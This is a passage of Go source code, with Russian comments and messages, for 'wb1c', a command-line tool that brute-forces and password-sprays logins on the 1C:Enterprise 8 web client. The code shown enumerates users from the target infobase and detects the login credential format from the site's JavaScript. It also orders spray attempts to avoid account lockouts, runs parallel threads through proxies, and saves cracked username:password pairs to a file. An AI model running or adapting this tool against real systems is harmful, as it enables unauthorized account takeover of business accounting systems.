		if pr.Status != 200 || pr.Body == "" {
			continue
		}
		for _, m := range reScriptSrc.FindAllStringSubmatch(pr.Body, -1) {
			if len(m) > 1 {
				addRef(pr.URL, m[1])
			}
		}
	}
	// 2) известный путь loader'а
	loader := "scripts/mod_main_loader.js?sysver=" + url.QueryEscape(version)
	bases := []string{d.GivenURL}
	if d.RootURL != "" && d.RootURL != d.GivenURL {
		bases = append(bases, d.RootURL)
	}
	for _, b := range bases {
		if isLocaleSegment(lastSegment(b)) {
			addRef(b+"/", loader)
		} else {
			for _, l := range d.candidateLocales() {
				addRef(b+"/"+l+"/", loader)
			}
			addRef(b+"/", loader)
		}
	}
	const maxJS = 24 << 20
	fetched := 0
	for _, u := range jsURLs {
		if fetched >= 6 {
			break
		}
		r := doRequestLimit("GET", u, nil, "", nil, maxJS)
		if r.Err != "" || r.Status != 200 || len(r.Body) < 500 {
			continue
		}
		fetched++
		if p := detectProtoFromJS(r.Body); p != protoAuto {
			d.addNote("формат cred определён по JS цели (%s): %s", u, p)
			return p
		}
	}
	return protoAuto
}

// ---------- UTF-16 / файлы ----------

// decodeUTF16LE декодирует байты UTF-16 LE в строку.
func decodeUTF16LE(b []byte) string {
	if len(b)%2 != 0 {
		b = b[:len(b)-1]
	}
	runes := make([]rune, len(b)/2)
	for i := range runes {
		runes[i] = rune(b[2*i]) | rune(b[2*i+1])<<8
	}
	return string(runes)
}

// decodeUTF16BE декодирует байты UTF-16 BE в строку.
func decodeUTF16BE(b []byte) string {
	if len(b)%2 != 0 {
		b = b[:len(b)-1]
	}
	runes := make([]rune, len(b)/2)
	for i := range runes {
		runes[i] = rune(b[2*i])<<8 | rune(b[2*i+1])
	}
	return string(runes)
}

// looksLikeUTF16LE проверяет, похож ли файл на UTF-16 LE без BOM.
// В UTF-16 LE нечётные байты (старший байт пары) для кириллицы = 0x04, для ASCII = 0x00.
func looksLikeUTF16LE(data []byte) bool {
	if len(data) < 8 || len(data)%2 != 0 {
		return false
	}
	check := len(data)
	if check > 200 {
		check = 200
	}
	matches := 0
	for i := 1; i < check; i += 2 {
		if data[i] == 0x00 || data[i] == 0x04 {
			matches++
		}
	}
	return matches*2 > check
}

// decodeTextBytes определяет кодировку по BOM (или эвристике) и возвращает текст в UTF-8.
func decodeTextBytes(data []byte) string {
	switch {
	case bytes.HasPrefix(data, []byte{0xEF, 0xBB, 0xBF}):
		return string(data[3:]) // UTF-8 BOM
	case bytes.HasPrefix(data, []byte{0xFF, 0xFE}):
		return decodeUTF16LE(data[2:]) // UTF-16 LE
	case bytes.HasPrefix(data, []byte{0xFE, 0xFF}):
		return decodeUTF16BE(data[2:]) // UTF-16 BE
	default:
		if looksLikeUTF16LE(data) {
			return decodeUTF16LE(data) // UTF-16 LE без BOM
		}
		return string(data)
	}
}

// parseLines разбивает текст на непустые очищенные строки.
func parseLines(text string) []string {
	text = strings.ReplaceAll(text, "\r\n", "\n")
	text = strings.ReplaceAll(text, "\r", "\n")
	var result []string
	for _, line := range strings.Split(text, "\n") {
		line = strings.Map(func(r rune) rune {
			if unicode.IsControl(r) || !unicode.IsPrint(r) {
				return -1
			}
			return r
		}, line)
		line = strings.TrimSpace(line)
		if line != "" {
			result = append(result, line)
		}
	}
	return result
}

// loadLinesFromFile загружает строки из файла с поддержкой UTF-8, UTF-8 BOM, UTF-16 LE/BE.
func loadLinesFromFile(filename string) ([]string, error) {
	data, err := os.ReadFile(filename)
	if err != nil {
		return nil, err
	}
	return parseLines(decodeTextBytes(data)), nil
}

// countFileLines считает строки используя ту же логику что loadLinesFromFile.
// Для UTF-8 без BOM использует стриминг (экономия памяти для больших файлов паролей).
func countFileLines(filename string) int {
	f, err := os.Open(filename)
	if err != nil {
		log.Printf("Не удалось открыть файл %s: %v", filename, err)
		return 0
	}
	defer f.Close()

	header := make([]byte, 200)
	n, _ := f.Read(header)
	header = header[:n]

	needsFull := bytes.HasPrefix(header, []byte{0xEF, 0xBB, 0xBF}) ||
		bytes.HasPrefix(header, []byte{0xFF, 0xFE}) ||
		bytes.HasPrefix(header, []byte{0xFE, 0xFF}) ||
		looksLikeUTF16LE(header)
	if needsFull {
		f.Close()
		lines, err := loadLinesFromFile(filename)
		if err != nil {
			return 0
		}
		return len(lines)
	}

	if _, err := f.Seek(0, io.SeekStart); err != nil {
		return 0
	}
	scanner := bufio.NewScanner(f)
	count := 0
	for scanner.Scan() {
		line := strings.Map(func(r rune) rune {
			if unicode.IsControl(r) || !unicode.IsPrint(r) {
				return -1
			}
			return r
		}, scanner.Text())
		if strings.TrimSpace(line) != "" {
			count++
		}
	}
	return count
}

// feedPasswordsFromFile читает файл паролей построчно и отправляет задачи в канал.
// UTF-8 файлы читаются потоком без загрузки в память; UTF-16 загружаются полностью.
func feedPasswordsFromFile(filename string, users []string, jobs chan<- job) error {
	f, err := os.Open(filename)
	if err != nil {
		return err
	}
	defer f.Close()

	header := make([]byte, 200)
	n, _ := f.Read(header)
	header = header[:n]

	needsFull := bytes.HasPrefix(header, []byte{0xEF, 0xBB, 0xBF}) ||
		bytes.HasPrefix(header, []byte{0xFF, 0xFE}) ||
		bytes.HasPrefix(header, []byte{0xFE, 0xFF}) ||
		looksLikeUTF16LE(header)
	if needsFull {
		f.Close()
		lines, err := loadLinesFromFile(filename)
		if err != nil {
			return err
		}
		for _, password := range lines {
			for _, username := range users {
				jobs <- job{username, password}
			}
		}
		return nil
	}

	if _, err := f.Seek(0, io.SeekStart); err != nil {
		return err
	}
	scanner := bufio.NewScanner(f)
	for scanner.Scan() {
		password := strings.Map(func(r rune) rune {
			if unicode.IsControl(r) || !unicode.IsPrint(r) {
				return -1
			}
			return r
		}, scanner.Text())
		password = strings.TrimSpace(password)
		if password == "" {
			continue
		}
		for _, username := range users {
			jobs <- job{username, password}
		}
	}
	return scanner.Err()
}

// uniqueStrings убирает дубликаты, сохраняя порядок.
func uniqueStrings(input []string) []string {
	seen := make(map[string]bool)
	var result []string
	for _, s := range input {
		if !seen[s] {
			seen[s] = true
			result = append(result, s)
		}
	}
	return result
}

// uniqueStringsSorted убирает дубликаты и сортирует строки.
func uniqueStringsSorted(input []string) []string {
	result := uniqueStrings(input)
	sort.Strings(result)
	return result
}

// ---------- Вывод ----------

// makeProgressBar возвращает цветной ASCII прогресс-бар.
func makeProgressBar(done, total int64, width int) string {
	if total == 0 {
		return clGray + "[" + strings.Repeat("-", width) + "]" + clReset
	}
	filled := int(float64(done) / float64(total) * float64(width))
	if filled > width {
		filled = width
	}
	inner := clGreen + strings.Repeat("=", filled)
	if filled < width {
		inner += ">" + clReset + clGray + strings.Repeat(" ", width-filled-1)
	}
	return clGray + "[" + inner + clGray + "]" + clReset
}

// formatETA форматирует оставшееся время.
func formatETA(d time.Duration) string {
	d = d.Round(time.Second)
	if d <= 0 {
		return "0s"
	}
	h := int(d.Hours())
	m := int(d.Minutes()) % 60
	s := int(d.Seconds()) % 60
	if h > 0 {
		return fmt.Sprintf("%dh%02dm%02ds", h, m, s)
	}
	if m > 0 {
		return fmt.Sprintf("%dm%02ds", m, s)
	}
	return fmt.Sprintf("%ds", s)
}

func printProbes(d *discovery) {
	for _, p := range d.Probes {
		if p.Err != "" {
			fmt.Fprintf(os.Stderr, "  %s[ERR]%s %s — %s\n", clRed, clReset, p.URL, p.Err)
			continue
		}
		color := clGreen
		if p.Status >= 400 {
			color = clRed
		} else if p.Status >= 300 {
			color = clYellow
		}
		ct := p.ContentType
		if ct == "" {
			ct = "-"
		}
		extra := ""
		if p.FinalURL != "" && p.FinalURL != p.URL {
			extra += " -> " + p.FinalURL
		}
		fmt.Fprintf(os.Stderr, "  %s[%d]%s %s  %s(%s, %d байт)%s%s\n",
			color, p.Status, clReset, p.URL, clGray, ct, p.Size, clReset, extra)
	}
}

func printDiscovery(d *discovery) {
	fmt.Fprintf(os.Stderr, "\n%sДиагностика публикации 1С%s\n", clBold, clReset)
	fmt.Fprintf(os.Stderr, "  %sURL:%s        %s\n", clBold, clReset, d.GivenURL)
	fmt.Fprintf(os.Stderr, "  %sКорень:%s     %s\n", clBold, clReset, d.RootURL)
	if d.Version != "" {
		fmt.Fprintf(os.Stderr, "  %sВерсия:%s     %s%s%s  %s(%s)%s\n", clBold, clReset, clGreen+clBold, d.Version, clReset, clGray, d.VersionFrom, clReset)
	} else {
		fmt.Fprintf(os.Stderr, "  %sВерсия:%s     %sне найдена%s\n", clBold, clReset, clRed+clBold, clReset)
	}
	if d.Locale != "" {
		fmt.Fprintf(os.Stderr, "  %sЛокаль:%s     %s  %s(%s)%s\n", clBold, clReset, d.Locale, clGray, d.LocaleFrom, clReset)
	} else {
		fmt.Fprintf(os.Stderr, "  %sЛокаль:%s     %sне определена%s (будут проверены ru_RU, en_US)\n", clBold, clReset, clGray, clReset)
	}
	fmt.Fprintf(os.Stderr, "  %sdefault.vrd:%s %v\n", clBold, clReset, d.DefaultVRD)
	fmt.Fprintf(os.Stderr, "\n  %sОтветы сервера:%s\n", clBold, clReset)
	printProbes(d)
	fmt.Fprintf(os.Stderr, "\n  %sКандидаты URL входа:%s\n", clBold, clReset)
	for _, u := range d.LoginCandidates {
		fmt.Fprintf(os.Stderr, "    %s\n", u)
	}
	fmt.Fprintf(os.Stderr, "\n  %sКандидаты URL списка пользователей:%s\n", clBold, clReset)
	for _, u := range d.UsersCandidates {
		fmt.Fprintf(os.Stderr, "    %s\n", u)
	}
	if len(d.Notes) > 0 {
		fmt.Fprintf(os.Stderr, "\n  %sЗаметки:%s\n", clBold, clReset)
		for _, n := range d.Notes {
			fmt.Fprintf(os.Stderr, "    %s- %s%s\n", clYellow, n, clReset)
		}
	}
}

func printVersionFailure(rawURL string, d *discovery) {
	fmt.Fprintf(os.Stderr, "\n%sНе удалось определить версию 1С.%s\n", clRed+clBold, clReset)
	fmt.Fprintf(os.Stderr, "URL: %s\n", rawURL)
	fmt.Fprintf(os.Stderr, "Проверенные адреса:\n")
	printProbes(d)
	if len(d.Notes) > 0 {
		fmt.Fprintf(os.Stderr, "\nЗаметки:\n")
		for _, n := range d.Notes {
			fmt.Fprintf(os.Stderr, "  - %s\n", n)
		}
	}
	fmt.Fprintf(os.Stderr, "\nВозможные причины и решения:\n")
	fmt.Fprintf(os.Stderr, "  1) Версия не отдаётся в HTML (кастомная/SSO-страница входа, WAF, неверный путь). Укажите версию вручную: -V 8.3.xx.xxxx\n")
	fmt.Fprintf(os.Stderr, "  2) Проверьте URL публикации: обычно https://host/<имя_публикации> (без /e1cib/..., без /index.html)\n")
	fmt.Fprintf(os.Stderr, "  3) Запустите с -probe — покажет коды ответов, редиректы, локаль и кандидатов URL входа/пользователей\n")
	fmt.Fprintf(os.Stderr, "  4) Если вход выполняется через OIDC/SSO, парольный вход e1cib/login может быть отключён в default.vrd\n\n")
}

// ---------- Разбор аргументов ----------

// extractTarget вынимает URL из любой позиции (флаги Go останавливаются на первом non-flag),
// корректно пропуская значения флагов (например -proxy http://...).
func extractTarget(args []string) (baseURL string, filtered []string) {
	valueFlags := map[string]bool{
		"u": true, "U": true, "p": true, "P": true, "o": true, "V": true,
		"locale": true, "proxy": true, "ua": true, "t": true, "delay": true,
		"timeout": true, "retries": true, "proto": true,
	}
	filtered = []string{os.Args[0]}
	for i := 0; i < len(args); i++ {
		a := args[i]
		if strings.HasPrefix(a, "-") && a != "-" {
			filtered = append(filtered, a)
			name := strings.TrimLeft(a, "-")
			if strings.Contains(name, "=") {
				continue
			}
			if valueFlags[name] && i+1 < len(args) {
				i++
				filtered = append(filtered, args[i])
			}
			continue
		}
		if baseURL == "" {
			baseURL = a
			continue
		}
		filtered = append(filtered, a)
	}
	return baseURL, filtered
}

type runStats struct {
	tried   atomic.Int64
	hits    atomic.Int64
	netErr  atomic.Int64
	http429 atomic.Int64
	http403 atomic.Int64
	noLic   atomic.Bool
}

func main() {
	baseURLArg, filtered := extractTarget(os.Args[1:])
	os.Args = filtered

	userFlag := flag.String("u", "", "Имя пользователя для проверки пароля")
	usersFileFlag := flag.String("U", "", "Файл со списком пользователей")
	passwordFlag := flag.String("p", "", "Пароль для перебора")
	passwordFlagSet := false
	passwordsFileFlag := flag.String("P", "", "Файл со списком паролей")
	getUsersFlag := flag.Bool("l", false, "Получить список пользователей из информационной базы")
	verboseFlag := flag.Bool("v", false, "Выводить все попытки, включая неудачные")
	threadsFlag := flag.Int("t", 1, "Количество параллельных потоков")
	outputFlag := flag.String("o", "", "Файл для сохранения результатов")
	versionFlag := flag.String("V", "", "Версия 1С вручную (напр. 8.3.24.1691), если не определяется автоматически")
	localeFlag := flag.String("locale", "", "Язык публикации (ru_RU, en_US ...); определяется автоматически")
	protoFlag := flag.String("proto", "auto", "Протокол входа: auto, legacy (cred=base64(user:pass) в query), bs (cred=base64(user\\bpass) в query), token (AES-токен в JSON)")
	probeFlag := flag.Bool("probe", false, "Только диагностика: показать версию, локаль, ответы сервера и URL; не перебирать")
	proxyFlag := flag.String("proxy", "", "Прокси: http://host:port, https://... или socks5://host:port")
	timeoutFlag := flag.Int("timeout", 30, "Таймаут HTTP-запроса, секунд")
	delayFlag := flag.Int("delay", 0, "Пауза между попытками в каждом потоке, мс")
	retriesFlag := flag.Int("retries", 2, "Повторы при сетевых ошибках и HTTP 429/5xx")
	uaFlag := flag.String("ua", defaultUA, "User-Agent")

	flag.Usage = func() {
		fmt.Fprintf(os.Stderr, "wb1c — перебор учётных данных веб-клиента 1С:Предприятие 8\n\n")
		fmt.Fprintf(os.Stderr, "Использование: wb1c [флаги] <URL>\n")
		fmt.Fprintf(os.Stderr, "  Флаги можно указывать до или после URL. URL — адрес публикации, напр. https://host/base\n\n")
		fmt.Fprintf(os.Stderr, "Флаги:\n")
		flag.PrintDefaults()
		fmt.Fprintf(os.Stderr, "\nПримеры:\n")
		fmt.Fprintf(os.Stderr, "  wb1c -probe https://host/base\n")
		fmt.Fprintf(os.Stderr, "  wb1c -u admin -p pass https://host/base\n")
		fmt.Fprintf(os.Stderr, "  wb1c -u admin -P pass.txt -t 10 -delay 200 https://host/base/en_US\n")
		fmt.Fprintf(os.Stderr, "  wb1c -V 8.3.24.1691 -u admin -p pass https://host/base\n")
	}

	flag.Parse()
	flag.Visit(func(f *flag.Flag) {
		if f.Name == "p" {
			passwordFlagSet = true
		}
	})

	if baseURLArg == "" {
		if args := flag.Args(); len(args) > 0 {
			baseURLArg = args[0]
		}
	}
	if baseURLArg == "" {
		flag.Usage()
		log.Fatal("URL не указан!")
	}

	givenURL, rootURL, localeIn, err := normalizeURL(baseURLArg)
	if err != nil {
		log.Fatalf("Некорректный URL %q: %v", baseURLArg, err)
	}

	httpCfg.proxy = *proxyFlag
	httpCfg.timeout = time.Duration(*timeoutFlag) * time.Second
	if *timeoutFlag <= 0 {
		httpCfg.timeout = 30 * time.Second
	}
	httpCfg.retries = *retriesFlag
	if httpCfg.retries < 0 {
		httpCfg.retries = 0
	}
	if *uaFlag != "" {
		httpCfg.ua = *uaFlag
	}
	if err := setupHTTP(); err != nil {
		log.Fatalf("%v", err)
	}

	d := discover(givenURL, rootURL, localeIn)
	if *localeFlag != "" {
		loc := normalizeLocale(*localeFlag)
		if loc == "" {
			log.Fatalf("Некорректная локаль %q (ожидается вид ru_RU / en_US)", *localeFlag)
		}
		d.Locale = loc
		d.LocaleFrom = "задана -locale"
		d.addLocale(loc)
		d.LoginCandidates = buildEndpointCandidates("login", givenURL, rootURL, d)
		d.UsersCandidates = buildEndpointCandidates("users", givenURL, rootURL, d)
	}

	version := d.Version
	if *versionFlag != "" {
		v := strings.TrimSpace(*versionFlag)
		if !reVersionStrict.MatchString(v) {
			log.Fatalf("Некорректная версия %q (ожидается вид 8.3.24.1691)", *versionFlag)
		}
		version = v
		d.Version = v
		d.VersionFrom = "задано -V"
	}

	// Режим только диагностики
	if *probeFlag {
		printDiscovery(d)
		if ur, err := fetchUsers(d); err == nil {
			stats := fmt.Sprintf("%s; строк в ответе: %d, байт: %d", ur.UsedURL, ur.RawLines, ur.RawBytes)
			if ur.RawLines > len(ur.Users) {
				stats += fmt.Sprintf(", дублей/пустых отброшено: %d", ur.RawLines-len(ur.Users))
			}
			if ur.Truncated {
				stats += ", ОТВЕТ УСЕЧЁН НА 4 МБ"
			}
			fmt.Fprintf(os.Stderr, "\n  %sСписок пользователей доступен:%s %d шт. (%s)\n", clGreen, clReset, len(ur.Users), stats)
			for i, u := range ur.Users {
				if i >= 10 {
					fmt.Fprintf(os.Stderr, "    ... ещё %d\n", len(ur.Users)-10)
					break
				}
				fmt.Fprintf(os.Stderr, "    %s\n", u)
			}
		} else {
			fmt.Fprintf(os.Stderr, "\n  %sСписок пользователей недоступен:%s %v\n", clYellow, clReset, err)
		}
		if d.Version == "" {
			fmt.Fprintf(os.Stderr, "\n  %sВерсия не определена — используйте -V 8.3.xx.xxxx или проверьте URL публикации.%s\n", clYellow, clReset)
			os.Exit(1)
		}
		fmt.Fprintln(os.Stderr)
		os.Exit(0)
	}

	// Режим только получения списка пользователей
	usersOnly := *getUsersFlag && *userFlag == "" && *usersFileFlag == "" && !passwordFlagSet && *passwordsFileFlag == ""
	if usersOnly {
		ur, err := fetchUsers(d)
		if err != nil {
			log.Fatalf("Не удалось получить список пользователей: %v", err)
		}
		if len(ur.Users) == 0 {
			log.Fatal("Не удалось получить список пользователей!")
		}
		log.Printf("Найдено пользователей: %d (URL: %s; строк в ответе: %d; байт: %d)",
			len(ur.Users), ur.UsedURL, ur.RawLines, ur.RawBytes)
		if ur.RawLines > len(ur.Users) {
			log.Printf("Дублей/пустых строк отброшено: %d", ur.RawLines-len(ur.Users))
		}
		if ur.Truncated {
			log.Printf("Предупреждение: ответ сервера превысил 4 МБ и был усечён — список может быть неполным")
		}
		for _, user := range ur.Users {
			fmt.Println(user)
		}
		if *outputFlag != "" {
			if err := os.WriteFile(*outputFlag, []byte(strings.Join(ur.Users, "\n")+"\n"), 0644); err != nil {
				log.Printf("Ошибка сохранения: %v", err)
			} else {
				log.Printf("Список сохранён в %s", *outputFlag)
			}
		}
		os.Exit(0)
	}

	if version == "" {
		printVersionFailure(baseURLArg, d)
		os.Exit(1)
	}

	// Загружаем пользователей
	var users []string
	if *userFlag != "" {
		users = append(users, *userFlag)
	}
	if *usersFileFlag != "" {
		lines, err := loadLinesFromFile(*usersFileFlag)
		if err != nil {
			log.Printf("Ошибка чтения файла с пользователями (%s): %v", *usersFileFlag, err)
		} else if len(lines) == 0 {
			log.Printf("Предупреждение: файл пользователей пустой или кодировка не распознана: %s", *usersFileFlag)
		} else {
			users = append(users, lines...)
		}
	}
	if *getUsersFlag {
		fetched, err := fetchUsers(d)
		if err != nil {
			log.Printf("Ошибка получения пользователей с сервера: %v", err)
		} else {
			users = append(users, fetched.Users...)
			if *verboseFlag {
				log.Printf("С сервера получено пользователей: %d (строк в ответе: %d)", len(fetched.Users), fetched.RawLines)
			}
			if fetched.Truncated {
				log.Printf("Предупреждение: ответ сервера со списком пользователей превысил 4 МБ и был усечён")
			}
		}
	}
	users = uniqueStringsSorted(users)
	if len(users) == 0 {
		log.Fatal("Пользователи не загружены!")
	}

	// Подсчёт паролей
	var inlinePws []string
	if passwordFlagSet {
		inlinePws = []string{*passwordFlag}
	}
	pwFileCount := 0
	if *passwordsFileFlag != "" {
		pwFileCount = countFileLines(*passwordsFileFlag)
		if pwFileCount == 0 {
			log.Printf("Предупреждение: файл паролей пустой или недоступен: %s", *passwordsFileFlag)
		}
	}
	pwTotal := len(inlinePws) + pwFileCount
	if pwTotal == 0 {
		log.Fatal("Пароли не загружены!")
	}

	// Спрей-режим: много пользователей, мало паролей — перебираем один пароль по всем.
	// Порядок: for password → for user (защита от блокировок аккаунтов).
	// Брут-режим: несколько пользователей, много паролей — перебираем все пароли на каждого.
	sprayMode := len(users) > pwTotal

	var sprayPws []string
	if sprayMode {
		sprayPws = append(sprayPws, inlinePws...)
		if *passwordsFileFlag != "" {
			lines, err := loadLinesFromFile(*passwordsFileFlag)
			if err != nil {
				log.Printf("Ошибка чтения файла паролей: %v", err)
			} else {
				sprayPws = append(sprayPws, lines...)
			}
		}
		sprayPws = uniqueStrings(sprayPws)
		pwTotal = len(sprayPws)
	}

	// Калибровка: выбираем рабочий URL входа, протокол cred и запоминаем ответ сервера на заведомо неверные данные.
	forcedProto, perr := parseProtocol(*protoFlag)
	if perr != nil {
		log.Fatalf("%v", perr)
	}
	detectedProto := protoAuto
	if forcedProto == protoAuto {
		detectedProto = detectLoginProto(d, version)
		if detectedProto != protoAuto {
			log.Printf("Формат cred по JS цели: %s", detectedProto)
		}
	}
	cal, err := calibrate(d, version, d.Locale, forcedProto, detectedProto)
	if err != nil {
		log.Fatalf("Не удалось определить URL входа: %v\nЗапустите с -probe для диагностики.", err)
	}
	if cal.Warning != "" {
		log.Printf("%sПредупреждение:%s %s", clYellow, clReset, cal.Warning)
	}

	// Ctrl+C
	st := &runStats{}
	sigChan := make(chan os.Signal, 1)
	signal.Notify(sigChan, os.Interrupt, syscall.SIGTERM)
	var outFile *os.File
	var outMu sync.Mutex
	go func() {
		<-sigChan
		outMu.Lock()
		if outFile != nil {
			outFile.Sync()
			outFile.Close()
		}
		outMu.Unlock()
		fmt.Fprintf(os.Stderr, "\n%sПрервано.%s проверено: %d, найдено: %d\n", clYellow, clReset, st.tried.Load(), st.hits.Load())
		if *outputFlag != "" && st.hits.Load() > 0 {
			fmt.Fprintf(os.Stderr, "Найденное сохранено в %s\n", *outputFlag)
		}
		os.Exit(0)
	}()

	total := int64(len(users)) * int64(pwTotal)
	workers := *threadsFlag
	if workers < 1 {
		workers = 1
	}

	// Шапка
	modeStr := clCyan + "брут" + clReset
	if sprayMode {
		modeStr = clYellow + "спрей" + clReset
	}
	localeShow := d.Locale
	if localeShow == "" {
		localeShow = "-"
	}
	fmt.Fprintln(os.Stderr)
	fmt.Fprintf(os.Stderr, "  %sЦель:%s    %s%s%s  %s(v%s, %s)%s\n",
		clBold, clReset, clCyan+clBold, d.GivenURL, clReset, clGray, version, localeShow, clReset)
	fmt.Fprintf(os.Stderr, "  %sВход:%s    %s%s%s  %s[%s]%s\n", clBold, clReset, clGray, cal.LoginURL, clReset, clGray, cal.Proto, clReset)
	fmt.Fprintf(os.Stderr, "  %sРежим:%s   %s  %s|%s  польз.: %s%d%s  %s|%s  паролей: %s%d%s  %s|%s  попыток: %s%d%s\n",
		clBold, clReset, modeStr,
		clGray, clReset, clBold, len(users), clReset,
		clGray, clReset, clBold, pwTotal, clReset,
		clGray, clReset, clBold, total, clReset)
	fmt.Fprintf(os.Stderr, "  %sПотоков:%s %s%d%s", clBold, clReset, clBold, workers, clReset)
	if *delayFlag > 0 {
		fmt.Fprintf(os.Stderr, "  %s|%s  пауза: %s%d мс%s", clGray, clReset, clBold, *delayFlag, clReset)
	}
	fmt.Fprintf(os.Stderr, "\n\n")

	jobs := make(chan job, workers*4)
	var wg sync.WaitGroup
	var mu sync.Mutex
	var results []string
	hitColor := clGreen + clBold

	start := time.Now()

	// Прогресс-бар (отключается в verbose-режиме)
	progressDone := make(chan struct{})
	var progressWg sync.WaitGroup
	if !*verboseFlag {
		progressWg.Add(1)
		go func() {
			defer progressWg.Done()
			ticker := time.NewTicker(200 * time.Millisecond)
			defer ticker.Stop()
			for {
				select {
				case <-ticker.C:
					n := st.tried.Load()
					elapsed := time.Since(start).Seconds()
					speed := 0.0
					if elapsed > 0.5 {
						speed = float64(n) / elapsed
					}
					eta := "?"
					if speed > 0 && total > n {
						eta = formatETA(time.Duration(float64(total-n) / speed * float64(time.Second)))
					}
					pct := float64(n) * 100 / float64(total)
					bar := makeProgressBar(n, total, 30)
					line := fmt.Sprintf("  %s  %s%d%s/%d  %s%.1f%%%s  %s%.0f/s%s  ETA %s%s%s",
						bar,
						clBold, n, clReset, total,
						clCyan, pct, clReset,
						clGray, speed, clReset,
						clYellow, eta, clReset)
					mu.Lock()
					fmt.Fprintf(os.Stderr, "\r%-80s", line)
					mu.Unlock()
				case <-progressDone:
					return
				}
			}
		}()
	}

	delay := time.Duration(*delayFlag) * time.Millisecond
	if delay < 0 {
		delay = 0
	}

	writeHit := func(username, password string) {
		if *outputFlag == "" {
			return
		}
		if outFile == nil {
			f, err := os.OpenFile(*outputFlag, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
			if err != nil {
				log.Printf("Ошибка открытия файла результатов: %v", err)
				return
			}
			outFile = f
		}
		if _, err := fmt.Fprintf(outFile, "%s:%s\n", username, password); err != nil {
			log.Printf("Ошибка записи результата: %v", err)
		}
	}

	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for j := range jobs {
				n := st.tried.Add(1)
				if *verboseFlag {
					log.Printf("[%d/%d] %s:%s", n, total, j.username, j.password)
				}
				resp := loginAttempt(cal.Proto, cal.LoginURL, version, d.Locale, j.username, j.password)
				switch {
				case resp.Err != "":
					st.netErr.Add(1)
				case resp.Status == 429:
					st.http429.Add(1)
				case resp.Status == 403:
					st.http403.Add(1)
				case resp.Status == 400 && reNoLicense.Match(resp.Body):
					if st.noLic.CompareAndSwap(false, true) {
						log.Printf("%s!%s Сервер сообщает об отсутствии свободных лицензий (HTTP 400) — часть попыток может быть отклонена", clYellow, clReset)
					}
				}
				if isLoginSuccess(resp, cal) {
					mu.Lock()
					st.hits.Add(1)
					results = append(results, fmt.Sprintf("%s:%s", j.username, j.password))
					writeHit(j.username, j.password)
					if !*verboseFlag {
						fmt.Fprintf(os.Stderr, "\r%-80s\r", "")
					}
					fmt.Printf("%s[+]%s %s%s%s : %s%s%s\n",
						hitColor, clReset,
						clCyan, j.username, clReset,
						clYellow, j.password, clReset)
					mu.Unlock()
					logout(cal.LoginURL, resp)
				} else if *verboseFlag {
					extra := ""
					if resp.Err != "" {
						extra = " (" + resp.Err + ")"
					} else {
						extra = fmt.Sprintf(" (HTTP %d", resp.Status)
						if descr := serverDescr(resp.Body); descr != "" {
							extra += ", " + descr
						}
						extra += ")"
					}
					log.Printf("%s[-]%s %s:%s%s", clGray, clReset, j.username, j.password, extra)
				}
				if delay > 0 {
					time.Sleep(delay)
				}
			}
		}()
	}

	if sprayMode {
		// Спрей: for password → for user (один пароль на всех, потом следующий)
		for _, pass := range sprayPws {
			for _, user := range users {
				jobs <- job{user, pass}
			}
		}
	} else {
		// Брут: for password → for user, пароли стримятся из файла
		for _, pass := range inlinePws {
			for _, user := range users {
				jobs <- job{user, pass}
			}
		}
		if *passwordsFileFlag != "" {
			if err := feedPasswordsFromFile(*passwordsFileFlag, users, jobs); err != nil {
				log.Printf("Ошибка чтения файла паролей: %v", err)
			}
		}
	}
	close(jobs)
	wg.Wait()

	close(progressDone)
	progressWg.Wait()
	elapsed := time.Since(start).Round(time.Second)
	fmt.Fprintf(os.Stderr, "\r%-80s\r\n", "")
	foundColor := clGray
	if len(results) > 0 {
		foundColor = clGreen + clBold
	}
	fmt.Fprintf(os.Stderr, "  %sЗавершено%s  %s|%s  проверено: %s%d%s  %s|%s  найдено: %s%d%s  %s|%s  время: %s%s%s\n",
		clBold, clReset,
		clGray, clReset, clBold, st.tried.Load(), clReset,
		clGray, clReset, foundColor, len(results), clReset,
		clGray, clReset, clCyan, elapsed, clReset)

	if st.netErr.Load() > 0 || st.http429.Load() > 0 || st.http403.Load() > 0 {
		fmt.Fprintf(os.Stderr, "  %sОшибки:%s сетевых: %d  HTTP 429: %d  HTTP 403: %d\n",
			clGray, clReset, st.netErr.Load(), st.http429.Load(), st.http403.Load())
	}
	if st.hits.Load() > 0 && *outputFlag != "" {
		fmt.Fprintf(os.Stderr, "  %sРезультаты сохранены в %s%s\n", clGray, *outputFlag, clReset)
	}
	fmt.Fprintln(os.Stderr)

	if outFile != nil {
		outFile.Sync()
		outFile.Close()
	}
}
